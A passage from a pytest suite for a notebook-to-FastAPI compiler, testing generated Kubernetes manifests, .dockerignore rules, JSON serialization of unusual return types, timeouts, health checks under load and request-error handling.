    imports = ["lib2to3", "msilib", "nis", "ossaudiodev", "spwd", "cgi"]
    deps = resolve_requirements(imports)
    names = {d.split("==")[0] for d in deps}

    assert names.isdisjoint({"lib2to3", "msilib", "nis", "ossaudiodev", "spwd"})
    assert "legacy-cgi" in names

    write_requirements(imports, str(tmp_path))
    assert "Left out of requirements.txt: lib2to3, msilib, nis, ossaudiodev, spwd" in capsys.readouterr().out
    assert "spwd" not in (tmp_path / "requirements.txt").read_text()


def test_kubernetes_manifest_content_runs_the_container_as_the_dockerfiles_non_root_uid():
    """The Dockerfile drops to `appuser` (uid 1000); `USER appuser` is a name
    the kubelet cannot verify, so the manifest must pin the numeric uid and
    forbid privilege escalation rather than leave the pod's defaults.
    """

    content = kubernetes_manifest_content("generated", [])

    assert "runAsNonRoot: true" in content
    assert "runAsUser: 1000" in content
    assert "allowPrivilegeEscalation: false" in content
    assert 'drop: ["ALL"]' in content
    assert "--uid 1000" in dockerfile_content()


def test_kubernetes_manifest_content_points_public_url_at_its_own_service():
    """The app's localhost:8000 default made /docs' "Try it out" target the
    viewer's own machine; in a cluster the reachable address is the Service
    this manifest defines, and an explicitly chosen URL must be left alone.
    """

    env_vars = [{
        "name": "NOTEBOOK_API_PUBLIC_URL",
        "default": "http://localhost:8000",
        "description": "...",
    }]
    content = kubernetes_manifest_content("My_App", env_vars)

    assert 'name: NOTEBOOK_API_PUBLIC_URL\n              value: http://my-app\n' in content
    assert "localhost:8000" not in content

    env_vars[0]["default"] = "https://api.example.com"
    content = kubernetes_manifest_content("My_App", env_vars)

    assert "value: https://api.example.com" in content


def test_compiled_kubernetes_manifest_declares_resource_requests_and_a_memory_limit(tmp_path):
    """The Deployment in the compiled kubernetes.yaml must give the scheduler
    requests and cap memory, and stay valid YAML with the probes after it.
    """
    notebook = nbformat.v4.new_notebook(cells=[
        nbformat.v4.new_code_cell("def add(a: int, b: int) -> int:\n    \"add\"\n    return a + b\n"),
    ])
    nb_path = tmp_path / "nb.ipynb"
    nbformat.write(notebook, nb_path)
    out = tmp_path / "out" / "app.py"
    compile_notebook_to_api(str(nb_path), str(out))

    manifest = (tmp_path / "out" / "kubernetes.yaml").read_text()
    resources = (
        "          resources:\n"
        "            requests:\n"
        "              cpu: 100m\n"
        "              memory: 256Mi\n"
        "              ephemeral-storage: 128Mi\n"
        "            limits:\n"
        "              memory: 1Gi\n"
        "              ephemeral-storage: 2Gi\n"
        "          livenessProbe:\n"
    )

    assert resources in manifest
    assert "cpu: 100m" in manifest and manifest.count("cpu:") == 1


def test_compiled_app_keeps_a_function_whose_cell_ends_in_a_call_introspection_query(
    tmp_path, monkeypatch
):
    """`df.head(3)?` / `?summarize(rows)` -- an introspection query on a call
    carrying arguments -- left `ast.parse` failing on the whole cell, so the
    function defined in that same cell silently never became an endpoint.
    """
    from fastapi.testclient import TestClient

    notebook = nbformat.v4.new_notebook(cells=[
        nbformat.v4.new_code_cell(
            "def triple(n: int) -> int:\n"
            "    \"Triple n.\"\n"
            "    return n * 3\n\n"
            "print(len('x'))\n"
            "triple(2)?\n"
        ),
        nbformat.v4.new_code_cell(
            "def quad(n: int) -> int:\n"
            "    \"Quadruple n.\"\n"
            "    return n * 4\n\n"
            "??quad(2)\n"
        ),
    ])
    nb_path = tmp_path / "nb.ipynb"
    nbformat.write(notebook, nb_path)
    out = tmp_path / "callq" / "app.py"
    compile_notebook_to_api(str(nb_path), str(out))

    monkeypatch.setenv("NOTEBOOK_API_KEY", "k")
    monkeypatch.syspath_prepend(str(tmp_path))
    import importlib

    module = importlib.import_module("callq.app")
    client = TestClient(module.app)
    headers = {"X-API-Key": "k"}

    assert client.post("/triple", json={"n": 2}, headers=headers).json() == {"result": 6}
    assert client.post("/quad", json={"n": 2}, headers=headers).json() == {"result": 8}


def test_compiled_dockerignore_excludes_per_environment_env_files(tmp_path):
    """`.env.production` / `.env.staging` hold the same real secrets as `.env`
    but match neither `.env` nor `.env.local` / `.env.*.local`, so a
    `docker build .` from the compiled directory baked them into an image
    layer. Checked against the .dockerignore a real compile writes.
    """
    from fnmatch import fnmatch

    notebook = nbformat.v4.new_notebook(cells=[
        nbformat.v4.new_code_cell("def add(a: int, b: int) -> int:\n    \"add\"\n    return a + b\n"),
    ])
    nb_path = tmp_path / "nb.ipynb"
    nbformat.write(notebook, nb_path)
    compile_notebook_to_api(str(nb_path), str(tmp_path / "built" / "app.py"))

    patterns = [
        line for line in (tmp_path / "built" / ".dockerignore").read_text().splitlines()
        if line.strip()
    ]

    for name in (".env.production", ".env.staging", ".env.prod.local"):
        assert any(fnmatch(name, pattern) for pattern in patterns), name
    assert not any(fnmatch("app.py", pattern) for pattern in patterns)


def test_readme_workflow_sample_notebook_serves_correct_results_over_http(
    tmp_path, monkeypatch
):
    """The README's headline workflow end to end: compile notebooks/
    sample.ipynb, start the generated app with its documented default
    X-API-Key, and call every endpoint it advertises -- not just check that
    the files exist. Covers arithmetic, a multi-type payload (int, float,
    str) returning a dict, the auth requirement, validation and /health.
    """
    import importlib

    from fastapi.testclient import TestClient

    # The sample notebook imports these; CI installs only requirements.txt.
    pytest.importorskip("pandas")
    pytest.importorskip("numpy")

    compile_notebook(
        str(PROJECT_ROOT / "notebooks" / "sample.ipynb"),
        str(tmp_path / "readme_app"),
    )

    monkeypatch.delenv("NOTEBOOK_API_KEY", raising=False)
    monkeypatch.syspath_prepend(str(tmp_path))
    client = TestClient(importlib.import_module("readme_app.app").app)
    headers = {"X-API-Key": "notebook-to-api-dev-key"}

    assert client.get("/health").json() == {"status": "healthy"}
    assert client.post("/add", json={"a": 2, "b": 3}, headers=headers).json() == {"result": 5}
    assert client.post("/multiply", json={"a": 4, "b": 5}, headers=headers).json() == {"result": 20}

    predict = client.post(
        "/predict",
        json={"age": 30, "salary": 50000.0, "city": "Paris"},
        headers=headers,
    )
    assert predict.status_code == 200, predict.text
    assert isinstance(predict.json()["result"], dict)
    assert "score" in predict.json()["result"]

    assert client.post("/add", json={"a": 2, "b": 3}).status_code == 401
    assert client.post("/add", json={"a": "x", "b": 3}, headers=headers).status_code == 422
    paths = client.get("/openapi.json").json()["paths"]
    assert {"/add", "/multiply", "/predict"} <= set(paths)


def test_compiled_app_runs_cells_in_the_order_the_notebook_was_executed(tmp_path):
    """A notebook run out of file order (helper defined in a later cell, run
    first) raised NameError on import of the generated module."""

    notebook = nbformat.v4.new_notebook()
    uses_helper = nbformat.v4.new_code_cell("OFFSET = helper(10)\n")
    defines_helper = nbformat.v4.new_code_cell(
        "def helper(x):\n    return x * 2\n\n"
        "def shifted(n: int) -> int:\n    return n + OFFSET\n"
    )
    uses_helper.execution_count = 2
    defines_helper.execution_count = 1
    notebook.cells.extend([uses_helper, defines_helper])
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

response = TestClient(app).post(
    "/shifted", json={{"n": 1}},
    headers={{"X-API-Key": "notebook-to-api-dev-key"}},
)
assert response.status_code == 200, response.text
assert response.json()["result"] == 21, response.json()
print("EXECUTION_ORDER_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir), capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "EXECUTION_ORDER_E2E_OK" in proc.stdout


def test_extract_code_cells_keeps_file_order_when_execution_counts_are_incomplete():
    from backend.parser.notebook_parser import extract_code_cells

    notebook = nbformat.v4.new_notebook()
    first = nbformat.v4.new_code_cell("a = 1")
    second = nbformat.v4.new_code_cell("b = 2")
    first.execution_count = 2
    notebook.cells.extend([first, second])  # second was never run

    assert extract_code_cells(notebook) == ["a = 1", "b = 2"]


def test_compiled_app_does_not_leak_all_caps_constant_mutations_between_requests(tmp_path):
    """A function updating an ALL_CAPS dict in place leaked that change into
    every later request; lower-case module state still persists on purpose."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(nbformat.v4.new_code_cell(
        "DEFAULTS = {'base': 0}\n"
        "calls = []\n\n"
        "def tag(key: str) -> dict:\n"
        "    DEFAULTS[key] = 1\n"
        "    calls.append(key)\n"
        "    return {'seen': sorted(DEFAULTS), 'calls': len(calls)}\n"
    ))
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}
first = client.post("/tag", json={{"key": "a"}}, headers=headers).json()["result"]
second = client.post("/tag", json={{"key": "b"}}, headers=headers).json()["result"]
assert first == {{"seen": ["a", "base"], "calls": 1}}, first
assert second == {{"seen": ["b", "base"], "calls": 2}}, second
print("CONSTANT_ISOLATION_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir), capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "CONSTANT_ISOLATION_E2E_OK" in proc.stdout


def test_compiled_app_returns_a_decimal_a_float_cannot_hold_as_an_exact_string(tmp_path):
    """Decimal('12345678901234567890.123456789') was rounded to
    1.2345678901234567e+19 by float(); ordinary Decimals stay numeric."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(nbformat.v4.new_code_cell(
        "from decimal import Decimal\n\n"
        "def exact() -> Decimal:\n"
        "    return Decimal('12345678901234567890.123456789')\n\n"
        "def usual() -> dict:\n"
        "    return {'a': Decimal('19.99'), 'b': Decimal('3'), 'c': Decimal('NaN')}\n"
    ))
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}
exact = client.post("/exact", json={{}}, headers=headers).json()["result"]
usual = client.post("/usual", json={{}}, headers=headers).json()["result"]
assert exact == "12345678901234567890.123456789", exact
assert usual == {{"a": 19.99, "b": 3, "c": None}}, usual
print("DECIMAL_EXACT_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir), capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "DECIMAL_EXACT_E2E_OK" in proc.stdout


def test_compiled_app_info_hides_endpoint_names_when_docs_are_disabled(tmp_path):
    """NOTEBOOK_API_DISABLE_DOCS hid /openapi.json but the unauthenticated
    GET /info still listed every endpoint name."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell("def secret_report(a: int) -> int:\n    return a\n")
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

import os
from fastapi.testclient import TestClient

def info(disable):
    os.environ["NOTEBOOK_API_DISABLE_DOCS"] = disable
    for name in [n for n in sys.modules if n == "generated" or n.startswith("generated.")]:
        del sys.modules[name]
    from generated.app import app
    return TestClient(app).get("/info").json()

shown = info("false")
assert shown["endpoints"] == ["/secret_report"], shown
hidden = info("true")
assert "secret_report" not in str(hidden), hidden
assert hidden["endpoint_count"] == 1, hidden
print("INFO_DISABLE_DOCS_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir), capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "INFO_DISABLE_DOCS_E2E_OK" in proc.stdout


def test_compiled_app_returns_the_content_of_an_open_file_instead_of_an_empty_object(tmp_path):
    """A function returning an open file object came back as a silent `{}`."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(nbformat.v4.new_code_cell(
        "import tempfile\n\n"
        "def text_file(t: str):\n"
        "    f = tempfile.TemporaryFile('w+')\n"
        "    f.write(t)\n"
        "    return f\n\n"
        "def binary_file(b: bytes):\n"
        "    f = tempfile.TemporaryFile()\n"
        "    f.write(b)\n"
        "    return f\n"
    ))
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import base64
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}
text = client.post("/text_file", json={{"t": "a,b\\n1,2\\n"}}, headers=headers)
assert text.status_code == 200 and text.json()["result"] == "a,b\\n1,2\\n", text.text
raw = bytes([0, 255, 1, 2])
uri = "data:application/octet-stream;base64," + base64.b64encode(raw).decode()
binary = client.post("/binary_file", json={{"b": uri}}, headers=headers)
assert binary.status_code == 200 and binary.json()["result"] == uri, binary.text
print("OPEN_FILE_RESULT_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir), capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "OPEN_FILE_RESULT_E2E_OK" in proc.stdout


def test_compiled_app_serializes_a_large_int_list_without_the_per_element_slow_path(tmp_path):
    """Every int in a big result walked the whole conversion chain: a
    1,000,000-int list spent ~3s in _json_safe. Plain None/bool/int now
    return immediately; compared against floats (which still take the full
    path) so the check does not depend on machine speed."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(nbformat.v4.new_code_cell(
        "def count(n: int) -> list:\n    return list(range(n))\n"
    ))
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys, time

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

import generated.app as g
from fastapi.testclient import TestClient

mixed = [None, True, False, 0, -1, 2**70]
assert g._json_safe(mixed) == mixed
assert g._json_safe(mixed)[1] is True

ints = list(range(200000))
floats = [float(i) for i in ints]
start = time.perf_counter(); g._json_safe(ints); int_time = time.perf_counter() - start
start = time.perf_counter(); g._json_safe(floats); float_time = time.perf_counter() - start
assert int_time < float_time / 2, (int_time, float_time)

response = TestClient(g.app).post(
    "/count", json={{"n": 5}}, headers={{"X-API-Key": "notebook-to-api-dev-key"}}
)
assert response.json() == {{"result": [0, 1, 2, 3, 4]}}, response.text
print("INT_FAST_PATH_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir), capture_output=True, text=True, timeout=120,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "INT_FAST_PATH_E2E_OK" in proc.stdout


def test_compiled_app_applies_the_request_timeout_to_a_slow_generator_function(tmp_path):
    """A generator function's body ran after the worker thread had returned,
    on the event loop and outside the timeout: this 3s generator answered 200
    after 3s despite a 1s NOTEBOOK_API_REQUEST_TIMEOUT_SECONDS. Failures
    inside the generator must still be reported as the function's own."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(nbformat.v4.new_code_cell(
        "import time\n\n"
        "def slow_rows(delay: float):\n"
        "    for i in range(3):\n"
        "        time.sleep(delay)\n"
        "        yield i\n\n"
        "def broken_rows():\n"
        "    yield 1\n"
        "    raise ValueError('bad row')\n"
    ))
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import os, sys, time

os.environ["NOTEBOOK_API_REQUEST_TIMEOUT_SECONDS"] = "1"
sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

start = time.perf_counter()
slow = client.post("/slow_rows", json={{"delay": 1.5}}, headers=headers)
elapsed = time.perf_counter() - start
assert slow.status_code == 504, (slow.status_code, slow.text)
assert elapsed < 3, elapsed

fast = client.post("/slow_rows", json={{"delay": 0.01}}, headers=headers)
assert fast.status_code == 200 and fast.json() == {{"result": [0, 1, 2]}}, fast.text

broken = client.post("/broken_rows", json={{}}, headers=headers)
assert broken.status_code == 500 and "ValueError" in broken.json()["detail"], broken.text
print("GENERATOR_TIMEOUT_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir), capture_output=True, text=True, timeout=120,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "GENERATOR_TIMEOUT_E2E_OK" in proc.stdout


def test_compiled_app_health_answers_while_the_worker_thread_pool_is_saturated(tmp_path):
    """GET /health was a plain `def` route sharing the thread pool with sync
    notebook calls, so 45 slow requests (pool of 40) made it hang, failing
    the Kubernetes liveness probe of a healthy-but-busy pod."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(nbformat.v4.new_code_cell(
        "import time\n\ndef hold(s: float) -> float:\n    time.sleep(s)\n    return s\n"
    ))
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import asyncio, sys, time

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

import httpx
from generated.app import app

async def main():
    transport = httpx.ASGITransport(app=app)
    async with httpx.AsyncClient(transport=transport, base_url="http://t") as client:
        headers = {{"X-API-Key": "notebook-to-api-dev-key"}}
        jobs = [
            asyncio.create_task(client.post("/hold", json={{"s": 2}}, headers=headers))
            for _ in range(45)
        ]
        await asyncio.sleep(0.5)
        start = time.perf_counter()
        response = await asyncio.wait_for(client.get("/health"), timeout=1)
        head = await asyncio.wait_for(client.head("/health"), timeout=1)
        elapsed = time.perf_counter() - start
        assert response.status_code == 200 and response.json() == {{"status": "healthy"}}
        assert head.status_code == 200
        assert elapsed < 1, elapsed
        await asyncio.gather(*jobs)

asyncio.run(main())
print("HEALTH_UNDER_LOAD_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir), capture_output=True, text=True, timeout=120,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "HEALTH_UNDER_LOAD_E2E_OK" in proc.stdout


def test_compiled_app_normalizes_a_blank_or_slash_terminated_public_url(tmp_path):
    """A blank NOTEBOOK_API_PUBLIC_URL (compose `${VAR:-}`) became the OpenAPI
    server URL "", and a trailing slash produced "https://host//add"."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell("def add(a: int, b: int) -> int:\n    return a + b\n")
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import os, sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

def server_url(value):
    if value is None:
        os.environ.pop("NOTEBOOK_API_PUBLIC_URL", None)
    else:
        os.environ["NOTEBOOK_API_PUBLIC_URL"] = value
    for name in [n for n in sys.modules if n == "generated" or n.startswith("generated.")]:
        del sys.modules[name]
    from generated.app import app
    return app.openapi()["servers"][0]["url"]

assert server_url(None) == "http://localhost:8000"
assert server_url("") == "http://localhost:8000"
assert server_url("   ") == "http://localhost:8000"
assert server_url("https://api.example.com/") == "https://api.example.com"
assert server_url(" https://api.example.com/v1/ ") == "https://api.example.com/v1"
print("PUBLIC_URL_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir), capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "PUBLIC_URL_E2E_OK" in proc.stdout


def test_compiled_app_explains_a_json_body_sent_without_a_json_content_type(tmp_path):
    """curl -d '{"a":1,"b":2}' (no Content-Type) answered "Input should be a
    valid dictionary or object" for a body that is a valid object."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell("def add(a: int, b: int) -> int:\n    return a + b\n")
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
key = {{"X-API-Key": "notebook-to-api-dev-key"}}

for headers in (key, {{**key, "Content-Type": "text/plain"}}):
    response = client.post("/add", content=b'{{"a": 1, "b": 2}}', headers=headers)
    assert response.status_code == 422, response.text
    [error] = response.json()["detail"]
    assert error["loc"] == ["body"], error
    assert "Content-Type: application/json" in error["msg"], error

# a real JSON content type keeps FastAPI's own message, and valid calls work
wrong_shape = client.post("/add", content=b"[1]", headers={{**key, "Content-Type": "application/json"}})
assert wrong_shape.status_code == 422
assert "Content-Type" not in wrong_shape.json()["detail"][0]["msg"], wrong_shape.text
ok = client.post("/add", json={{"a": 1, "b": 2}}, headers=key)
assert ok.status_code == 200 and ok.json() == {{"result": 3}}, ok.text
print("CONTENT_TYPE_HINT_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir), capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "CONTENT_TYPE_HINT_E2E_OK" in proc.stdout


def test_compiled_app_answers_an_unreadable_json_body_with_the_standard_422_shape(tmp_path):
    """A non-UTF-8 body or a 5000-digit integer answered a bare 400 "There was
    an error parsing the body"; it is now the same 422 detail list as every
    other malformed body, and other HTTP errors are untouched."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell("def add(a: int, b: int) -> int:\n    return a + b\n")
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key", "Content-Type": "application/json"}}

for body in (b'{{"a": 1, "b": "\\xff"}}', b'{{"a": ' + b"9" * 5000 + b', "b": 1}}'):
    response = client.post("/add", content=body, headers=headers)
    assert response.status_code == 422, (response.status_code, response.text)
    [error] = response.json()["detail"]
    assert error["type"] == "body_unreadable" and error["loc"] == ["body"], error
    assert "UTF-8" in error["msg"], error

# other HTTP errors keep their own status and body
assert client.post("/add", json={{"a": 1, "b": 2}}).status_code == 401
assert client.get("/add", headers=headers).status_code == 405
assert client.post("/nope", json={{}}, headers=headers).json() == {{"detail": "Not Found"}}
ok = client.post("/add", json={{"a": 1, "b": 2}}, headers=headers)
assert ok.status_code == 200 and ok.json() == {{"result": 3}}, ok.text
print("UNREADABLE_BODY_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir), capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "UNREADABLE_BODY_E2E_OK" in proc.stdout


def test_compiled_app_returns_timezone_objects_as_their_names(tmp_path):
    """A function returning datetime.timezone.utc or a ZoneInfo was a 500
    "not JSON-serializable"; it now answers the zone's name."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import datetime, zoneinfo\n"
            "def utc():\n    return datetime.timezone.utc\n"
            "def paris():\n    return zoneinfo.ZoneInfo('Europe/Paris')\n"
            "def stamp():\n    return datetime.datetime(2024, 1, 2, tzinfo=datetime.timezone.utc)\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}
for name, expected in (("utc", "UTC"), ("paris", "Europe/Paris")):
    response = client.post("/" + name, json={{}}, headers=headers)
    assert response.status_code == 200 and response.json() == {{"result": expected}}, (name, response.text)
stamp = client.post("/stamp", json={{}}, headers=headers)
assert stamp.status_code == 200 and stamp.json()["result"].startswith("2024-01-02T00:00:00"), stamp.text
print("TZINFO_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir), capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "TZINFO_E2E_OK" in proc.stdout


def test_compiled_app_writes_enum_dict_keys_as_their_values(tmp_path):
    """{Color.RED: 1} came back as {"Color.RED": 1} although the same member
    returned as a value is its value; keys now use the value too."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import enum\n"
            "class Color(enum.Enum):\n    RED = 'red'\n    BLUE = 2\n"
            "def counts():\n    return {Color.RED: 1, Color.BLUE: 2, 'plain': 3}\n"
            "def member():\n    return Color.RED\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}
response = client.post("/counts", json={{}}, headers=headers)
assert response.status_code == 200, response.text
assert response.json() == {{"result": {{"red": 1, "2": 2, "plain": 3}}}}, response.text
assert client.post("/member", json={{}}, headers=headers).json() == {{"result": "red"}}
print("ENUM_KEY_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir), capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "ENUM_KEY_E2E_OK" in proc.stdout


def test_compiled_app_reports_a_top_level_notebook_exit_instead_of_silently_ending(tmp_path):
    """A top-level sys.exit() in the notebook raised SystemExit during import,
    ending the server process silently; it is now a startup RuntimeError that
    names the cause, while a guarded exit() stays harmless."""

    def compile_and_import(name, source):
        notebook = nbformat.v4.new_notebook()
        notebook.cells.append(nbformat.v4.new_code_cell(source))
        notebook_path = tmp_path / f"{name}.ipynb"
        with open(notebook_path, "w", encoding="utf-8") as f:
            nbformat.write(notebook, f)
        workdir = tmp_path / name
        workdir.mkdir()
        script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

try:
    from generated.app import app
    from fastapi.testclient import TestClient
    r = TestClient(app).post("/f", json={{"x": 2}}, headers={{"X-API-Key": "notebook-to-api-dev-key"}})
    print("LOADED", r.json())
except BaseException as exc:
    print("FAILED", type(exc).__name__, exc)
"""
        return subprocess.run(
            [sys.executable, "-c", script],
            cwd=str(workdir), capture_output=True, text=True, timeout=60,
        )

    bad = compile_and_import(
        "bad", "import sys\ndef f(x: int):\n    return x\nsys.exit(0)\n"
    )
    assert "FAILED RuntimeError" in bad.stdout and "sys.exit()" in bad.stdout, bad.stdout + bad.stderr

    good = compile_and_import(
        "good",
        "import sys\ndef f(x: int):\n    return x\nif __name__ == '__main__':\n    sys.exit(0)\n",
    )
    assert "LOADED {'result': 2}" in good.stdout, good.stdout + good.stderr


def test_compiled_app_does_not_expose_a_function_the_notebook_overwrote_with_a_value(tmp_path):
